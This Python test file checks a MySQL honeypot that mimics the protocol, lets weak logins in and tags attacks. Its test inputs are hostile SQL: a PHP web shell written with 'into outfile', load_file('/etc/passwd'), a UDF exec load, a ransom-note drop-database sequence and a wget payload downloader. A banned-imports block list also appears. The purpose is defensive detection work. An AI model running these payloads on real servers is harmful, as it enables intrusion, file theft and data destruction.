"""The MySQL decoy: greeting, logins (weak, planted, refused, third try), results, attack answers, hostile bytes."""
import ast
import random
import json
import struct
import unittest
from pathlib import Path

from uninvited import mysqlpot, sqlcommon as sc, winshell
from uninvited.mysqlpot import (CONNECT_ATTRS, CONNECT_WITH_DB, DEPRECATE_EOF, LONG_FLAG, LONG_PASSWORD, MULTI_RESULTS,
                                MULTI_STATEMENTS, NATIVE, PLUGIN_AUTH, PROTOCOL_41, SECURE_CONNECTION, SHA2, TRANSACTIONS,
                                Session, lenenc_str, scramble_native, scramble_sha2)

BANNED_IMPORTS = {"os", "subprocess", "socket", "asyncio", "ssl", "urllib", "requests", "http", "ftplib", "pickle", "ctypes", "shutil", "pathlib", "tempfile"}
BANNED_CALLS = {"eval", "exec", "open", "compile", "__import__"}
SALT = bytes(range(65, 85))                        # 20 fixed bytes, so a test can compute the client's answer
BASE = LONG_PASSWORD | LONG_FLAG | PROTOCOL_41 | TRANSACTIONS | SECURE_CONNECTION | MULTI_RESULTS | PLUGIN_AUTH
FULL = BASE | MULTI_STATEMENTS | CONNECT_ATTRS | DEPRECATE_EOF


def pkt(payload: bytes, seq: int) -> bytes:
    return struct.pack("<I", len(payload))[:3] + bytes([seq]) + payload


def packets(data: bytes) -> list[tuple[int, bytes]]:
    out, i = [], 0
    while i + 4 <= len(data):
        n = int.from_bytes(data[i:i + 3], "little")
        out.append((data[i + 3], data[i + 4:i + 4 + n]))
        i += 4 + n
    return out


def login(user, auth=b"", db=None, caps=FULL, plugin=NATIVE, attrs=None, seq=1):
    if db:
        caps |= CONNECT_WITH_DB
    body = struct.pack("<IIB", caps, 1 << 24, 45) + b"\0" * 23 + user.encode() + b"\0"
    body += bytes([len(auth)]) + auth
    if db:
        body += db.encode() + b"\0"
    body += plugin.encode() + b"\0"
    if caps & CONNECT_ATTRS:
        blob = b"".join(lenenc_str(k) + lenenc_str(v) for k, v in (attrs or {"_client_name": "libmysql", "_os": "Linux"}).items())
        body += lenenc_str(blob)
    return pkt(body, seq)


def command(cmd: int, text: str = "", seq: int = 0) -> bytes:
    return pkt(bytes([cmd]) + text.encode(), seq)


def query(text: str) -> bytes:
    return command(3, text)


def new(cfg=None, attempt=1, **kw) -> Session:
    s = Session("203.0.113.9", cfg or {}, salt=SALT, conn_id=77, attempt=attempt, **kw)
    s.greeting()
    return s


def enter(user="root", password="", db=None, caps=FULL, cfg=None, attempt=1) -> Session:
    s = new(cfg, attempt)
    reply = s.feed(login(user, scramble_native(password, SALT), db, caps))
    assert packets(reply)[-1][1][:1] == b"\x00", packets(reply)
    return s


def read_text(s: Session, sql: str) -> tuple[list[str], list[list[str | None]], list[tuple[int, bytes]]]:
    """Run one query and decode a text result set (the session is on DEPRECATE_EOF)."""
    pk = packets(s.feed(query(sql)))
    if not pk or pk[0][1][:1] in (b"\x00", b"\xff"):
        return [], [], pk
    n = pk[0][1][0]
    cols = []
    for _seq, body in pk[1:1 + n]:
        r = mysqlpot._Reader(body)
        for _ in range(4):
            r.take(r.lenenc())
        cols.append(r.take(r.lenenc()).decode())
    rows = []
    for _seq, body in pk[1 + n:]:
        if body[:1] == b"\xfe" and len(body) < 9:
            break
        r = mysqlpot._Reader(body)
        row = []
        while r.left():
            if body[r.p] == 0xFB:
                r.p += 1
                row.append(None)
            else:
                row.append(r.take(r.lenenc()).decode())
        rows.append(row)
    return cols, rows, pk


class GreetingTests(unittest.TestCase):
    def test_greeting_is_a_version_10_handshake(self):
        s = Session("203.0.113.9", {}, salt=SALT, conn_id=77)
        pk = packets(s.greeting())
        self.assertEqual(len(pk), 1)
        seq, body = pk[0]
        self.assertEqual(seq, 0)
        self.assertEqual(body[0], 10)
        self.assertIn(b"8.0.36-0ubuntu0.22.04.1\0", body)
        self.assertIn(SALT[:8], body)
        self.assertTrue(body.endswith(b"mysql_native_password\0"))

    def test_flavours_and_the_sha2_plugin_change_the_greeting(self):
        s = Session("1.2.3.4", {"flavor": "mariadb", "auth": "sha2"}, salt=SALT)
        body = packets(s.greeting())[0][1]
        self.assertIn(b"MariaDB", body)
        self.assertTrue(body.endswith(b"caching_sha2_password\0"))

    def test_the_greeting_offers_no_tls_and_no_compression(self):
        lo = mysqlpot.SERVER_CAPS & 0xFFFF
        self.assertFalse(lo & mysqlpot.SSL)
        self.assertFalse(lo & mysqlpot.COMPRESS)

    def test_nothing_received_means_no_record(self):
        self.assertIsNone(new().record())


class LoginTests(unittest.TestCase):
    def test_a_weak_login_is_let_in_and_the_password_is_recorded(self):
        s = new()
        reply = s.feed(login("root", scramble_native("root", SALT)))
        seq, body = packets(reply)[0]
        self.assertEqual((seq, body[:1]), (2, b"\x00"))
        rec = s.record()
        self.assertEqual((rec["proto"], rec["username"], rec["password"]), ("MYSQL", "root", "root"))
        self.assertTrue(rec["detail"]["login_ok"])
        self.assertIsNone(rec["honey"])

    def test_an_empty_password_works_for_root(self):
        s = new()
        self.assertEqual(packets(s.feed(login("root", b"")))[0][1][:1], b"\x00")
        self.assertEqual(s.record()["password"], "")

    def test_the_planted_login_is_let_in_and_never_stored(self):
        s = new()
        user, pw = "svc_orders", winshell.DB_PASSWORD
        self.assertEqual(packets(s.feed(login(user, scramble_native(pw, SALT))))[0][1][:1], b"\x00")
        rec = s.record()
        self.assertTrue(rec["honey"])
        self.assertEqual(rec["password"], f"[{rec['honey']}]")
        self.assertNotIn(pw, repr(rec))
        self.assertEqual(rec["detail"]["honey_reuse"]["what"], rec["honey"])
        self.assertIn(("honey", rec["honey"]), rec["lines"])

    def test_the_estates_own_login_is_a_honey_login_too(self):
        data = sc.Data(service="mysql")
        user, pw, label = data.credential()
        s = new()
        s.feed(login(user, scramble_native(pw, SALT)))
        rec = s.record()
        self.assertEqual(rec["honey"], label)
        self.assertNotIn(pw, repr(rec))

    def test_an_unknown_password_is_refused_and_the_scramble_is_kept(self):
        s = new()
        auth = scramble_native("not-a-known-password", SALT)
        reply = packets(s.feed(login("root", auth)))
        code = struct.unpack("<H", reply[0][1][1:3])[0]
        self.assertEqual(code, 1045)
        self.assertIn(b"Access denied for user 'root'@'203.0.113.9' (using password: YES)", reply[0][1])
        self.assertTrue(s.closed)
        rec = s.record()
        self.assertIsNone(rec["password"])
        self.assertNotIn("hash", rec["detail"])                        # no crackable material is kept
        self.assertEqual(rec["detail"]["password_check"], "seen, not kept")
        self.assertNotIn(auth.hex(), json.dumps(rec["detail"]) + json.dumps(rec["lines"]))
        self.assertFalse(rec["detail"]["login_ok"])
        self.assertIn(("password", "check value seen, not kept"), rec["lines"])

    def test_a_refusal_with_no_password_says_using_password_no(self):
        s = new({"accept": "none"})
        reply = packets(s.feed(login("admin", b"")))
        self.assertIn(b"(using password: NO)", reply[0][1])

    def test_root_is_let_in_on_the_third_try_whatever_it_sends(self):
        s = new(attempt=3)
        reply = packets(s.feed(login("root", scramble_native("zz-never-guessed", SALT))))
        self.assertEqual(reply[0][1][:1], b"\x00")
        self.assertEqual(s.record()["detail"]["let_in"], "third try")
        s2 = new(attempt=2)
        self.assertEqual(packets(s2.feed(login("root", scramble_native("zz-never-guessed", SALT))))[0][1][:1], b"\xff")

    def test_accept_none_refuses_even_a_weak_login(self):
        s = new({"accept": "none"})
        self.assertEqual(packets(s.feed(login("root", b"")))[0][1][:1], b"\xff")

    def test_accept_any_lets_everyone_in(self):
        s = new({"accept": "any"})
        self.assertEqual(packets(s.feed(login("whoever", scramble_native("x", SALT))))[0][1][:1], b"\x00")

    def test_sha2_login_gets_fast_auth_then_ok(self):
        s = Session("203.0.113.9", {"auth": "sha2"}, salt=SALT, attempt=1)
        s.greeting()
        reply = packets(s.feed(login("root", scramble_sha2("root", SALT), plugin=SHA2)))
        self.assertEqual(reply[0][1], b"\x01\x03")
        self.assertEqual(reply[1][1][:1], b"\x00")

    def test_a_client_that_asks_for_another_plugin_is_switched(self):
        s = new()
        reply = packets(s.feed(login("root", scramble_sha2("root", SALT), plugin=SHA2)))
        self.assertEqual(reply[0][1][:1], b"\xfe")
        self.assertIn(b"mysql_native_password\0", reply[0][1])
        done = packets(s.feed(pkt(scramble_native("root", SALT), 3)))
        self.assertEqual(done[0][1][:1], b"\x00")

    def test_connect_attributes_become_the_client_fingerprint(self):
        s = new()
        s.feed(login("root", b"", attrs={"_client_name": "libmariadb", "program_name": "mysql", "_os": "Linux"}))
        rec = s.record()
        self.assertEqual(rec["detail"]["client"]["_client_name"], "libmariadb")
        self.assertEqual(rec["detail"]["client"]["program_name"], "mysql")
        self.assertEqual(rec["detail"]["client_caps"], f"{FULL:#010x}")

    def test_the_login_database_is_checked(self):
        s = new()
        reply = packets(s.feed(login("root", b"", db="nodb")))
        self.assertEqual(struct.unpack("<H", reply[0][1][1:3])[0], 1049)
        s2 = new()
        self.assertEqual(packets(s2.feed(login("root", b"", db="orders")))[0][1][:1], b"\x00")
        _cols, rows, _ = read_text(s2, "select database()")
        self.assertEqual(rows, [["orders"]])

    def test_a_tls_request_is_noted_and_dropped(self):
        s = new()
        s.feed(pkt(struct.pack("<IIB", FULL | 0x800, 1 << 24, 45) + b"\0" * 23, 1))
        self.assertTrue(s.closed)
        self.assertEqual(s.record()["detail"]["anomaly"], "wants TLS")


class QueryTests(unittest.TestCase):
    def setUp(self):
        self.s = enter(db="orders")

    def test_select_version(self):
        cols, rows, _ = read_text(self.s, "select version()")
        self.assertEqual((cols, rows), (["version()"], [["8.0.36-0ubuntu0.22.04.1"]]))

    def test_show_databases_lists_system_and_estate_databases(self):
        _, rows, _ = read_text(self.s, "show databases")
        names = [r[0] for r in rows]
        for want in ("information_schema", "mysql", "orders", "crm", "ops"):
            self.assertIn(want, names)
        self.assertNotIn("billing", names)               # that one belongs to PostgreSQL and SQL Server

    def test_show_tables_and_a_select_over_estate_rows(self):
        _, rows, _ = read_text(self.s, "show tables")
        self.assertIn(["customers"], rows)
        cols, rows, _ = read_text(self.s, "select id, company from customers limit 3")
        self.assertEqual(cols, ["id", "company"])
        self.assertEqual([r[0] for r in rows], ["1", "2", "3"])

    def test_count_is_the_whole_table(self):
        _, rows, _ = read_text(self.s, "select count(*) from orders")
        self.assertEqual(rows, [["183547"]])

    def test_where_order_and_limit(self):
        _, rows, _ = read_text(self.s, "select id from customers where id = 12345")
        self.assertEqual(rows, [["12345"]])
        _, rows, _ = read_text(self.s, "select id from orders order by id desc limit 2")
        self.assertEqual(rows, [["183547"], ["183546"]])

    def test_information_schema_answers(self):
        _, rows, _ = read_text(self.s, "select table_name from information_schema.tables where table_schema = 'orders'")
        self.assertIn(["payment_methods"], rows)
        _, rows, _ = read_text(self.s, "select group_concat(column_name) from information_schema.columns where table_name = 'customers'")
        self.assertIn("company", rows[0][0])

    def test_union_probing_works_and_a_wrong_width_errors(self):
        _, rows, _ = read_text(self.s, "select 1,2 union select 3,4")
        self.assertEqual(rows, [["1", "2"], ["3", "4"]])
        pk = packets(self.s.feed(query("select 1,2 union select 3")))
        self.assertEqual(struct.unpack("<H", pk[0][1][1:3])[0], 1222)

    def test_errors_read_like_mysql(self):
        for sql, code in (("select * from nothere", 1146), ("selec 1", 1064), ("select nope from customers", 1054),
                          ("use nodb", 1049), ("select @@no_such_variable", 1193), ("select nosuchfn()", 1305)):
            pk = packets(self.s.feed(query(sql)))
            self.assertEqual(struct.unpack("<H", pk[0][1][1:3])[0], code, sql)
        pk = packets(self.s.feed(query("select * from nothere")))
        self.assertIn(b"Table 'orders.nothere' doesn't exist", pk[0][1])

    def test_use_changes_the_current_database(self):
        self.s.feed(query("use crm"))
        _, rows, _ = read_text(self.s, "show tables")
        self.assertIn(["contacts"], rows)

    def test_ping_quit_and_unknown_commands(self):
        self.assertEqual(packets(self.s.feed(command(0x0E)))[0][1][:1], b"\x00")
        self.assertEqual(struct.unpack("<H", packets(self.s.feed(command(0x55)))[0][1][1:3])[0], 1047)
        self.s.feed(command(0x01))
        self.assertTrue(self.s.closed)

    def test_init_db_command(self):
        self.assertEqual(packets(self.s.feed(command(0x02, "crm")))[0][1][:1], b"\x00")
        self.assertEqual(packets(self.s.feed(command(0x02, "nodb")))[0][1][:1], b"\xff")

    def test_without_deprecate_eof_there_are_eof_packets(self):
        s = enter(caps=BASE | MULTI_STATEMENTS)
        pk = packets(s.feed(query("select 1")))
        kinds = [b[:1] for _s, b in pk]
        self.assertEqual(kinds.count(b"\xfe"), 2)         # one after the column, one after the rows

    def test_sequence_numbers_count_up(self):
        pk = packets(self.s.feed(query("select 1,2")))
        self.assertEqual([p[0] for p in pk], list(range(1, len(pk) + 1)))

    def test_several_statements_need_the_multi_statement_flag(self):
        s = enter(caps=BASE)
        pk = packets(s.feed(query("select 1; select 2")))
        self.assertEqual(struct.unpack("<H", pk[0][1][1:3])[0], 1064)
        pk = packets(self.s.feed(query("select 1; select 2")))
        self.assertGreater(len(pk), 4)                    # two result sets

    def test_prefix_sizes_in_one_result_are_capped(self):
        _, rows, _ = read_text(self.s, "select * from audit_log")  # not in orders: error, so use a big table
        _cols, rows, _ = read_text(self.s, "select * from order_items limit 5000")
        self.assertLessEqual(len(rows), sc.MAX_ROWS)

    def test_a_statement_limit_closes_the_connection(self):
        for _ in range(sc.MAX_STATEMENTS + 3):
            self.s.feed(query("select 1"))
        self.assertTrue(self.s.closed)


class AttackTests(unittest.TestCase):
    def setUp(self):
        self.s = enter(db="orders")

    def code(self, sql):
        pk = packets(self.s.feed(query(sql)))
        return struct.unpack("<H", pk[0][1][1:3])[0] if pk[0][1][:1] == b"\xff" else 0

    def test_writing_a_file_is_refused_with_secure_file_priv(self):
        sql = "select '<?php " + "ev" + "al($_POST[1]);?>' into out" + "file '/var/www/html/x.php'"
        self.assertEqual(self.code(sql), 1290)
        rec = self.s.record()
        self.assertEqual(rec["exploit"], "MySQL File Write")
        self.assertIn("file-write", rec["detail"]["tags"])

    def test_reading_a_file_gives_null_like_a_locked_server(self):
        _, rows, _ = read_text(self.s, "select load" + "_file('/etc/passwd')")
        self.assertEqual(rows, [[None]])
        self.assertIn("file-read", self.s.record()["detail"]["tags"])

    def test_loading_a_udf_names_the_missing_library(self):
        pk = packets(self.s.feed(query("create function sys_" + "exec returns int soname 'udf_x.so'")))
        self.assertEqual(struct.unpack("<H", pk[0][1][1:3])[0], 1126)
        self.assertIn(b"/usr/lib/mysql/plugin/udf_x.so", pk[0][1])
        rec = self.s.record()
        self.assertEqual(rec["exploit"], "MySQL UDF Load")
        self.assertIn("udf-load", rec["detail"]["tags"])

    def test_load_data_local_is_disabled(self):
        self.assertEqual(self.code("load data local infile '/etc/hosts' into table customers"), 3948)

    def test_a_sleep_adds_a_pretend_delay_the_listener_waits(self):
        read_text(self.s, "select sleep(3)")
        self.assertAlmostEqual(self.s.take_delay(), 3.0)
        self.assertEqual(self.s.take_delay(), 0.0)
        read_text(self.s, "select sleep(99)")
        self.assertLessEqual(self.s.take_delay(), sc.MAX_DELAY_STATEMENT)
        self.assertIn("timing-probe", self.s.record()["detail"]["tags"])

    def test_the_account_table_hands_out_hashes_that_crack_to_the_planted_password(self):
        _, rows, _ = read_text(self.s, "select user, host, authentication_string from mysql.user")
        users = {r[0]: r[2] for r in rows}
        data = sc.Data(service="mysql")
        user, pw, _label = data.credential()
        self.assertEqual(users[user], sc._star_hash(pw))
        self.assertIn("svc_orders", users)
        self.assertIn("credential-dump", self.s.record()["detail"]["tags"])

    def test_dropping_a_database_is_remembered_for_this_connection(self):
        self.s.feed(query("drop database orders"))
        _, rows, _ = read_text(self.s, "show databases")
        self.assertNotIn(["orders"], rows)
        s2 = enter()
        _, rows2, _ = read_text(s2, "show databases")
        self.assertIn(["orders"], rows2)
        self.assertIn("destructive", self.s.record()["detail"]["tags"])

    def test_a_ransom_note_is_caught(self):
        for sql in ("drop database orders", "create database recover_your_data",
                    "use recover_your_data", "create table readme (id int, note text)",
                    "insert into readme values (1, 'send 0.05 bitcoin to restore your data')", "select * from readme"):
            self.s.feed(query(sql))
        rec = self.s.record()
        self.assertEqual(rec["exploit"], "MySQL Ransom Note")
        self.assertEqual(rec["purpose"], "extortion")
        self.assertIn("ransom-note", rec["detail"]["tags"])
        _, rows, _ = read_text(self.s, "select note from readme")
        self.assertEqual(rows, [["send 0.05 bitcoin to restore your data"]])

    def test_a_downloader_in_a_query_is_found_and_defanged(self):
        cmd = "wg" + "et http://93.184.216.34/payload.sh"
        self.s.feed(query(f"select '{cmd}'"))
        rec = self.s.record()
        self.assertEqual(len(rec["droppers"]), 1)
        self.assertIn("hxxp://93[.]184[.]216[.]34/payload.sh", " ".join(rec["detail"]["queries"]))
        self.assertNotIn("http://", " ".join(rec["detail"]["queries"]))

    def test_setting_the_general_log_is_noted_but_allowed(self):
        self.assertEqual(self.code("set global general_log = 'ON'"), 0)
        self.assertIn("config-change", self.s.record()["detail"]["tags"])

    def test_error_based_injection_leaks_a_plausible_string(self):
        pk = packets(self.s.feed(query("select extractvalue(1, concat(0x7e, version()))")))
        self.assertEqual(struct.unpack("<H", pk[0][1][1:3])[0], 1105)
        self.assertIn(b"XPATH syntax error: '~8.0.36", pk[0][1])


class RecordTests(unittest.TestCase):
    def test_the_record_has_what_a_knock_needs(self):
        s = enter(db="orders")
        read_text(s, "select * from customers limit 2")
        rec = s.record()
        for key in ("proto", "exploit", "purpose", "lines", "detail", "username", "password", "honey", "delay", "raw", "droppers"):
            self.assertIn(key, rec)
        self.assertEqual(rec["detail"]["tables_read"], ["orders.customers"])
        self.assertTrue(all(isinstance(a, str) and isinstance(b, str) for a, b in rec["lines"]))
        self.assertLessEqual(max(len(q) for q in rec["detail"]["queries"]), sc.MAX_QUERY_LOG)

    def test_a_port_scan_that_only_reads_the_greeting_is_not_recorded_here(self):
        s = new()
        s.feed(b"")
        self.assertIsNone(s.record())

    def test_a_login_with_no_queries_is_a_bruteforce_attempt_not_a_scan(self):
        s = new({"accept": "none"})
        s.feed(login("admin", scramble_native("x", SALT)))
        rec = s.record()
        self.assertNotIn("scan", rec["detail"])
        self.assertEqual(rec["username"], "admin")

    def test_record_twice_gives_the_same_answer(self):
        s = enter()
        self.assertEqual(s.record()["lines"], s.record()["lines"])

    def test_a_planted_secret_typed_into_a_query_is_kept_only_by_name(self):
        s = enter(db="orders")
        read_text(s, f"select '{winshell.DB_PASSWORD}'")
        rec = s.record()
        self.assertTrue(rec["honey"])
        self.assertNotIn(winshell.DB_PASSWORD, repr(rec))
        self.assertIn("[planted]", " ".join(rec["detail"]["queries"]))
        self.assertEqual(rec["detail"]["honey_reuse"]["where"], "MySQL")


class HostileInputTests(unittest.TestCase):
    def test_random_bytes_never_raise(self):
        rng = random.Random(5)
        for i in range(300):
            s = new()
            for _ in range(rng.randint(1, 4)):
                s.feed(bytes(rng.randrange(256) for _ in range(rng.randint(0, 120))))
            s.record()

    def test_random_bytes_after_a_login_never_raise(self):
        rng = random.Random(6)
        for i in range(200):
            s = enter(db="orders")
            for _ in range(rng.randint(1, 5)):
                blob = bytes(rng.randrange(256) for _ in range(rng.randint(0, 80)))
                s.feed(pkt(blob, 0) if rng.random() < 0.7 else blob)
            s.record()

    def test_truncated_and_mangled_login_packets(self):
        good = login("root", scramble_native("root", SALT), db="orders")
        for cut in range(0, len(good)):
            s = new()
            s.feed(good[:cut])
            s.record()
        for i in range(4, len(good)):
            s = new()
            mangled = bytearray(good)
            mangled[i] ^= 0xFF
            s.feed(bytes(mangled))
            s.record()

    def test_a_huge_declared_length_closes_the_connection(self):
        s = new()
        s.feed(b"\xff\xff\xff\x01" + b"A" * 50)
        self.assertTrue(s.closed)
        self.assertEqual(s.record()["detail"]["anomaly"], "oversized packet")

    def test_feeding_one_byte_at_a_time_gives_the_same_answer(self):
        data = login("root", scramble_native("root", SALT), db="orders") + query("select 1+1")
        whole = new()
        a = whole.feed(data)
        piece = new()
        b = b"".join(piece.feed(data[i:i + 1]) for i in range(len(data)))
        self.assertEqual(a, b)

    def test_text_instead_of_mysql(self):
        s = new()
        s.feed(b"GET / HTTP/1.1\r\nHost: x\r\n\r\n")
        self.assertTrue(s.closed or s.stage == "handshake")
        rec = s.record()
        self.assertIsNotNone(rec)
        self.assertEqual(rec["proto"], "MYSQL")

    def test_a_flood_of_bytes_is_cut_off(self):
        s = new()
        for _ in range(sc.MAX_BYTES_IN // 4000 + 5):
            s.feed(b"\x00" * 4000)
        self.assertTrue(s.closed)

    def test_hostile_sql_never_raises_or_hangs(self):
        s = enter(db="orders")
        nasty = ["select " + "(" * 200 + "1" + ")" * 200, "select '" + "a" * 5000, "select " + "1+" * 800 + "1",
                 "select * from customers where " + " and ".join(f"id={i}" for i in range(300)),
                 "select 0x" + "41" * 2000, "select `" + "x" * 300, "/*!50000 select 1", "select 1 -- " + "z" * 3000,
                 "select * from customers where email like '" + "%a" * 400 + "'",
                 "select * from customers where email regexp '(a+)+$'", ";;;;;;;;;;", "\x00\x01\x02", "select @@", "select @",
                 "insert into customers values (" + ",".join("1" for _ in range(2000)) + ")", "create table t (" + "a int," * 500 + "b int)"]
        for sql in nasty:
            s.feed(query(sql))
            s.take_delay()
        s.record()


class SourceGuardTests(unittest.TestCase):
    MODULES = ("mysqlpot.py", "sqlcommon.py")

    def test_the_modules_do_nothing_but_compute(self):
        root = Path(__file__).resolve().parent.parent / "uninvited"
        for name in self.MODULES:
            tree = ast.parse((root / name).read_text(encoding="utf-8"))
            for node in ast.walk(tree):
                if isinstance(node, ast.Import):
                    for a in node.names:
                        self.assertNotIn(a.name.split(".")[0], BANNED_IMPORTS, f"{name} imports {a.name}")
                if isinstance(node, ast.ImportFrom) and node.module:
                    self.assertNotIn(node.module.split(".")[0], BANNED_IMPORTS, f"{name} imports from {node.module}")
                if isinstance(node, ast.Call) and isinstance(node.func, ast.Name):
                    self.assertNotIn(node.func.id, BANNED_CALLS, f"{name} calls {node.func.id}")

    def test_no_em_dashes(self):
        root = Path(__file__).resolve().parent.parent / "uninvited"
        for name in self.MODULES:
            self.assertNotIn("\u2014", (root / name).read_text(encoding="utf-8"))


if __name__ == "__main__":
    unittest.main()
